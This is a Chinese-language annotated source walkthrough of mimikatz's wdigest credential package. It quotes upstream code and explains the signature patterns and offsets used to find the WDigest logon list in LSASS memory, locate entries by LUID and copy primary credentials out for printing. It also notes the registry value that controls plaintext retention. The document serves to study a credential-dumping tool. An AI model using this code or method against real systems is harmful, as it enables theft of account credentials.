# wdigest：一个 sekurlsa 包的最小形态——特征定位、按 LUID 取条目、导出主凭据的拆解注释

- 上游位置：`mimikatz/`，即 <https://github.com/gentilkiwi/mimikatz> 提交 `7663c7cad24c964beb4e6601b7559388ac65edd4`，CC BY 4.0，作者 Benjamin Delpy（gentilkiwi），取得日期 2026-12-20。
- 对应原文：[上游原文/mimikatz/mimikatz/modules/sekurlsa/packages/kuhl_m_sekurlsa_wdigest.c](../上游原文/mimikatz/mimikatz/modules/sekurlsa/packages/kuhl_m_sekurlsa_wdigest.c)、[kuhl_m_sekurlsa_wdigest.h](../上游原文/mimikatz/mimikatz/modules/sekurlsa/packages/kuhl_m_sekurlsa_wdigest.h)。
- 代码围栏为上游节选，行号指原文文件；以 `// 【注】` 开头的整行或行尾注释为本库补写，其余字符未改动。未编译或运行。
- 为什么拿它当样例：wdigest.c 只有 71 行，完整展示了 sekurlsa 里一个 SSP 包的三个组成部分——`Module`（dll 名 + 是否已定位）、包描述 `KUHL_M_SEKURLSA_PACKAGE`、回调函数——其余包（msv1_0、kerberos、tspkg、cloudap…）都是同一骨架加更多字段偏移。

## 1. 特征码与偏移：在 `wdigest.dll` 里找 `l_LogSessList` 和主凭据字段偏移

```c
// 原文：上游原文/mimikatz/mimikatz/modules/sekurlsa/packages/kuhl_m_sekurlsa_wdigest.c:12-37（x64）
BYTE PTRN_WIN5_PasswdSet[]	= {0x48, 0x3b, 0xda, 0x74};
BYTE PTRN_WIN6_PasswdSet[]	= {0x48, 0x3b, 0xd9, 0x74};
KULL_M_PATCH_GENERIC WDigestReferences[] = {
	{KULL_M_WIN_BUILD_XP,		{sizeof(PTRN_WIN5_PasswdSet),	PTRN_WIN5_PasswdSet},	{0, NULL}, {-4, 36}},
	{KULL_M_WIN_BUILD_2K3,		{sizeof(PTRN_WIN5_PasswdSet),	PTRN_WIN5_PasswdSet},	{0, NULL}, {-4, 48}},
	{KULL_M_WIN_BUILD_VISTA,	{sizeof(PTRN_WIN6_PasswdSet),	PTRN_WIN6_PasswdSet},	{0, NULL}, {-4, 48}},
};
...
PKIWI_WDIGEST_LIST_ENTRY l_LogSessList = NULL;
LONG offsetWDigestPrimary = 0;

KUHL_M_SEKURLSA_PACKAGE kuhl_m_sekurlsa_wdigest_package = {L"wdigest", kuhl_m_sekurlsa_enum_logon_callback_wdigest, TRUE, L"wdigest.dll", {{{NULL, NULL}, 0, 0, NULL}, FALSE, FALSE}};
```

【注】x64 表里只有 XP、2K3、Vista 三项（行 15–19），8.1/10/11 没有单独条目，沿用 Vista 那一项的特征码 `0x48 0x3b 0xd9 0x74`（`cmp rbx, rcx; je` 一类指令）。`search_generic` 用 `kull_m_patch_getGenericFromBuild` 按构建号选表项（该函数在 `kull_m_patch.c`，未随本专题归档）；若某次更新改掉了命中处的指令，搜索失败就在回调末尾 `kprintf(L"KO")`（行 70）。`off0=-4` 给出的是 `l_LogSessList`（全局链表头）引用的指令位移位置，`off1=36/48` 直接是 `KIWI_WDIGEST_LIST_ENTRY` 内主凭据字段 `PrimaryCredentials` 的字节偏移——它不是一个引用，而是结构偏移，所以 `search_generic` 的 `genericOffset1` 输出直接把它写进 `offsetWDigestPrimary`（不读内存）。x86 下则按 8.1、10、10 1809 各有一项（行 26–33）。

【注】`KUHL_M_SEKURLSA_PACKAGE`（`kuhl_m_sekurlsa.h` 定义，未随本专题归档）各字段：`name`（命令行里 `sekurlsa::wdigest` 的 `wdigest`）、`callback`、`needAdmin`（`TRUE`）、`Module.Name`（`L"wdigest.dll"`，用于按名字找已加载模块的基址与大小）、`Module`（`KUHL_M_SEKURLSA_LIB`，含 `Informations`、`isInit`）。

## 2. 回调：每个登录会话调用一次

`kuhl_m_sekurlsa_wdigest` 调 `kuhl_m_sekurlsa_getLogonData(kuhl_m_sekurlsa_wdigest_single_package, 1)`，后者先枚举登录会话（第 3 节注释的 `LogonSessionList` 链表），对每个会话构造 `PKIWI_BASIC_SECURITY_LOGON_SESSION_DATA pData` 再调回调。因此回调里的 `pData->LogonId` 是当前要处理的会话 LUID。

```c
// 原文：上游原文/mimikatz/mimikatz/modules/sekurlsa/packages/kuhl_m_sekurlsa_wdigest.c:47-71
void CALLBACK kuhl_m_sekurlsa_enum_logon_callback_wdigest(IN PKIWI_BASIC_SECURITY_LOGON_SESSION_DATA pData)
{
	KULL_M_MEMORY_ADDRESS aLocalMemory = {NULL, &KULL_M_MEMORY_GLOBAL_OWN_HANDLE}, aLsassMemory = {NULL, pData->cLsass->hLsassMem};
	SIZE_T taille;
	BOOL wasNotInit = !kuhl_m_sekurlsa_wdigest_package.Module.isInit;
	
	if(kuhl_m_sekurlsa_wdigest_package.Module.isInit || kuhl_m_sekurlsa_utils_search_generic(pData->cLsass, &kuhl_m_sekurlsa_wdigest_package.Module, WDigestReferences, ARRAYSIZE(WDigestReferences), (PVOID *) &l_LogSessList, NULL, NULL, &offsetWDigestPrimary))
	{
		#if defined(_M_ARM64)
		if(wasNotInit)
			l_LogSessList = (PKIWI_WDIGEST_LIST_ENTRY)((PBYTE)l_LogSessList + sizeof(RTL_CRITICAL_SECTION));
		#endif
		aLsassMemory.address = l_LogSessList;
		taille = offsetWDigestPrimary + sizeof(KIWI_GENERIC_PRIMARY_CREDENTIAL);
		if(aLsassMemory.address = kuhl_m_sekurlsa_utils_pFromLinkedListByLuid(&aLsassMemory, FIELD_OFFSET(KIWI_WDIGEST_LIST_ENTRY, LocallyUniqueIdentifier), pData->LogonId))
		{
			if(aLocalMemory.address = LocalAlloc(LPTR, taille))
			{
				if(kull_m_memory_copy(&aLocalMemory, &aLsassMemory, taille))
					kuhl_m_sekurlsa_genericCredsOutput((PKIWI_GENERIC_PRIMARY_CREDENTIAL) ((PBYTE) aLocalMemory.address + offsetWDigestPrimary), pData, 0);
				LocalFree(aLocalMemory.address);
			}
		}
	} else kprintf(L"KO");
}
```

【注】分步读：
1. 行 53——`Module.isInit` 为假（第一次进回调）时调用 `search_generic`：传 `WDigestReferences`、输出 `&l_LogSessList`（`l_LogSessList` 将被设为全局链表头指针，`*genericPtr` 是指针值）与 `&offsetWDigestPrimary`（`genericOffset1` 输出）。同样它也把 `Module.isInit` 置为 `TRUE`；后续会话直接跳过搜索。
2. 行 59——`aLsassMemory.address = l_LogSessList`，即远端 `wdigest.dll` 里的链表头结点地址。
3. 行 61——在链表里按 `FIELD_OFFSET(KIWI_WDIGEST_LIST_ENTRY, LocallyUniqueIdentifier)` 找当前 LUID，返回该条目的远端地址（实现见 [utils-LogonSessionList特征定位.md](utils-LogonSessionList特征定位.md) 第 4 节）。
4. 行 60/63——`taille = offsetWDigestPrimary + sizeof(KIWI_GENERIC_PRIMARY_CREDENTIAL)`：只读到主凭据结构的末尾，不整条复制整个 `KIWI_WDIGEST_LIST_ENTRY`。
5. 行 65–66——把 `taille` 字节从 LSASS 读进本地堆缓冲，再把 `aLocalMemory.address + offsetWDigestPrimary` 解释为 `PKIWI_GENERIC_PRIMARY_CREDENTIAL` 交给 `kuhl_m_sekurlsa_genericCredsOutput`，由它统一打印（`UserNameDomain`、NTLM、SHA1、明文哈希等字段取决于该结构里哪些标志非零）。
6. 行 61 未找到（某些会话不在该链表里，如网络登录）时整个 `if` 不成立、无输出也是正常现象；行 70 的 `KO` 只在 `search_generic` 失败（特征码没命中）时打印。

【注】`wasNotInit`/`RTL_CRITICAL_SECTION` 的 ARM64 特判（行 55–58）是说过 ARM64 上 `l_LogSessList` 前多一个 `RTL_CRITICAL_SECTION`（该平台 `wdigest!lsass` 结构布局不同）；x64 上不编译。

## 3. 与“WDigest 是否还保留明文”的关系

本文件的代码只说明“mimikatz 去哪里、怎么读”；某个系统上是否还能读出明文口令，取决于 LSASS 是否在 `WDigest` 的 `PrimaryCredentials` 里保留明文——那是 `wdigest.dll` 的行为由 `HKLM\SYSTEM\CurrentControlSet\Control\SecurityProviders\WDigest\UseLogonCredential`（Windows 8.1+/Server 2012 R2 起默认 0，值 1 时保留）控制，不在本源码包内。本库对这条注册表项与概念只在 [机制与源码拆解.md](../机制与源码拆解.md) 第 2.2、4 节做文字说明，没有复制对应微软文档原文。

## 参考

- 机制说明：[机制与源码拆解.md](../机制与源码拆解.md) 第 2.2、3 节。
- 同批注释：[utils-LogonSessionList特征定位.md](utils-LogonSessionList特征定位.md)、[nt6-LSA内存加密与密钥获取.md](nt6-LSA内存加密与密钥获取.md)、[msv1_0-主凭据结构与版本偏移.md](msv1_0-主凭据结构与版本偏移.md)。
- 上游文件校验见 [上游原文/SHA256SUMS.txt](../上游原文/SHA256SUMS.txt)。
